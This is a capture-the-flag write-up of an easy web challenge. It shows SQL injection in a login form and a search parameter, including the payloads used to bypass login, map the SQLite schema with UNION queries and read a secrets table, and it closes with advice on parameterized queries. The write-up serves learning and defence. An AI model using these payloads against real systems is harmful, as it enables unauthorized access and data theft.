# Nile Connect

- **Category:** Web Security
- **Difficulty:** Easy (100 pts)
- **Flag format:** `bunabyte{...}`

## Overview

The target is an internal employee directory called Nile Connect. The prompt dropped two pretty clear hints: the login form was thrown together in an afternoon, and the directory search was copied from a tutorial. The goal was to get past login and pull whatever sat inside the vault.

## 1. Bypassing Login

The app exposed three main paths:

- `/login` — username and password form
- `/directory` — staff list (redirects to `/` when unauthenticated)
- `/contact` — help desk info

A bogus login (`admin` / `admin`) returned the expected `"Incorrect username or password."` error. Passing a single quote and SQL comment in the username field bypassed the check right away:

```text
username: admin'--
password: x
```

The server answered with a `302` redirect to `/directory` and set a session cookie (`sid=...`). That confirmed the login query was concatenating user input directly into SQL.

## 2. Finding the Database Engine

Logged in, `/directory` listed 10 employees with a search box backed by `?q=`. Sending a lone quote broke the query and leaked the error:

```text
/directory?q='
-> Search failed: unrecognized token: "'"
```

That error format points straight at **SQLite**.

## 3. Mapping the Schema With UNION Injection

The directory table displays 3 columns (**Name**, **Department**, **Title**), so I tested a 3-column `UNION SELECT`:

```text
/directory?q=%' UNION SELECT 'a','b','c'--
```

`a | b | c` rendered as a row in the table, confirming UNION-based injection. Next, I pulled the schema from `sqlite_master`:

```text
/directory?q=%' UNION SELECT name,type,sql FROM sqlite_master--
```

Three tables showed up:

- `employees(id, name, dept, title)`
- `users(id, username, password, display)`
- `vault(id, label, secret)`

## 4. Reading the Vault

Filtering out normal rows with `AND 1=0` made the output clean:

```text
/directory?q=%' AND 1=0 UNION SELECT label,secret,'x' FROM vault--
```

| label | secret |
| --- | --- |
| `break-glass-key` | `bunabyte{****************}` |

## Flag

```text
bunabyte{****************}
```

## Takeaway

Both issues boil down to the same root cause: string-concatenated SQL. Parameterized queries / prepared statements close both the auth bypass and the UNION injection cleanly.
